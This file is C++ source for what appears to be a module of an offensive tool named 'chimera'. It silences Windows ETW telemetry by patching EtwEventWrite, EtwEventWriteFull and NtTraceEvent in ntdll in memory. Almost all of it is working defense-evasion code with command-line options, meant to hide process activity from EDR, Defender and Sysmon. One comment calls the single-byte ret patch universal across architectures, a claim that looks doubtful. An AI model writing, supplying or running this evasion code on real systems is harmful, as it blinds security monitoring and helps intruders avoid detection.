// ETW Patching — MITRE T1562.006
//
// Windows Event Tracing feeds EDR, Defender, Sysmon simultaneously. Patching
// ntdll!EtwEventWrite with a single ret (0xC3) silences all ETW telemetry
// originating from the current process.
//
// Two modes:
//   "ret"      — patch EtwEventWrite with 0xC3 (single byte, standard).
//   "nttrace"  — additionally patch NtTraceEvent in ntdll to catch paths that
//                bypass EtwEventWrite and go directly to the Nt call.
//
// Reference: FuzzySecurity — ETW callbacks and sensor evasion

#include "common.h"
#include <cstring>

static bool patch_func(HMODULE mod, const char* name, const BYTE* patch, SIZE_T len) {
    FARPROC p = GetProcAddress(mod, name);
    if (!p) { ch_err("Could not resolve %s", name); return false; }

    ch_info("%s @ %p", name, p);
    ch_hex(p, 8, "before");

    DWORD old = 0;
    if (!VirtualProtect(p, len, PAGE_EXECUTE_READWRITE, &old)) {
        ch_err("VirtualProtect failed: 0x%lX", GetLastError());
        return false;
    }
    std::memcpy(p, patch, len);
    DWORD dummy = 0;
    VirtualProtect(p, len, old, &dummy);
    FlushInstructionCache(GetCurrentProcess(), p, len);

    ch_hex(p, 8, " after");
    return true;
}

int cmd_etw(int argc, char** argv) {
    const char* method = "ret";
    for (int i = 1; i < argc - 1; ++i) {
        if (std::strcmp(argv[i], "--method") == 0) method = argv[i + 1];
        if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera etw [--method ret|nttrace]\n");
            printf("  ret     — patch EtwEventWrite with ret (default, most reliable)\n");
            printf("  nttrace — also patch NtTraceEvent for deep coverage\n");
            return 0;
        }
    }

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) { ch_err("ntdll.dll not loaded (impossible)"); return 1; }

    // Single-byte ret — universal across architectures
    BYTE ret_patch[] = { 0xC3 };

    ch_info("ETW patching — method: %s", method);

    if (!patch_func(hNtdll, "EtwEventWrite", ret_patch, sizeof(ret_patch))) return 1;

    // EtwEventWriteFull is an alternate entry point some writers use
    patch_func(hNtdll, "EtwEventWriteFull", ret_patch, sizeof(ret_patch));

    if (std::strcmp(method, "nttrace") == 0) {
        // NtTraceEvent is the underlying syscall — patching here also silences
        // callers that go directly to Nt* (rare but used by native components).
#ifdef _M_X64
        // Return immediately with STATUS_SUCCESS
        BYTE nttrace_patch[] = { 0x48, 0x33, 0xC0, 0xC3 };  // xor rax, rax; ret
#else
        BYTE nttrace_patch[] = { 0x33, 0xC0, 0xC2, 0x10, 0x00 }; // xor eax,eax; ret 0x10
#endif
        patch_func(hNtdll, "NtTraceEvent", nttrace_patch, sizeof(nttrace_patch));
    }

    ch_ok("ETW telemetry silenced for this process.");
    ch_warn("Kernel-mode ETW providers (EDR kernel sensors) still receive data.");
    return 0;
}
